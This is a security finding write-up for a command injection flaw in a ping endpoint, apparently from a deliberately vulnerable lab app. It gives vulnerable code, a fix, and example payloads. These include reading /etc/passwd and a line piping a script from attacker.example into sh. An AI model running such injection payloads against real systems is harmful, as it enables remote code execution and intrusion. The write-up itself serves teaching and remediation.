# 05 — Command injection in the ping tool

| | |
| --- | --- |
| Severity | Critical |
| CVSS 3.1 | 9.8 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| CWE | CWE-78 Improper Neutralization of Special Elements used in an OS Command |
| Route | `GET /cmdi/?host=` |
| Code | `app/vulnerabilities/cmdi.py` |

## Description

The host field is interpolated into a shell command and executed with `shell=True`:

```python
command = f"ping -c 1 -W 1 {host}"
output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, timeout=10)
```

`shell=True` hands the string to `/bin/sh`, so `;`, `&&`, `|` and `$()` are interpreted. The host is never validated, so the shell does what the attacker writes.

## Exploitation

```
http://127.0.0.1:5000/cmdi/?host=127.0.0.1;id
```

```bash
curl -s "http://127.0.0.1:5000/cmdi/?host=127.0.0.1;id"
```

The page echoes the executed command and its output, so the result is visible directly. Anything else follows the same shape:

```
127.0.0.1; cat /etc/passwd
127.0.0.1; uname -a; whoami
127.0.0.1 && curl http://attacker.example/shell.sh | sh
```

## Evidence

![Command injection running id](screenshots/05-command-injection.png)

The output contains `uid=...` from `id`, which is not part of a ping.

## Impact

- Remote code execution with the privileges of the web process.
- Read and modify files, pivot to internal services, install persistence.
- On a container with a mounted socket or cloud role, full environment takeover.

## Fix

Never build a shell string. Pass an argument list with `shell=False`, and validate the host against a strict pattern:

```python
import ipaddress
import subprocess

def valid_host(value):
    try:
        ipaddress.ip_address(value)
        return True
    except ValueError:
        return value.replace("-", "").replace(".", "").isalnum() and len(value) <= 253

if not valid_host(host):
    abort(400)

result = subprocess.run(
    ["ping", "-c", "1", "-W", "1", host],
    capture_output=True,
    text=True,
    timeout=10,
    shell=False,
)
```

Prefer a library over a subprocess when one exists, and run the service as an unprivileged user in a container with no extra capabilities.

## References

- OWASP Command Injection
- CWE-78
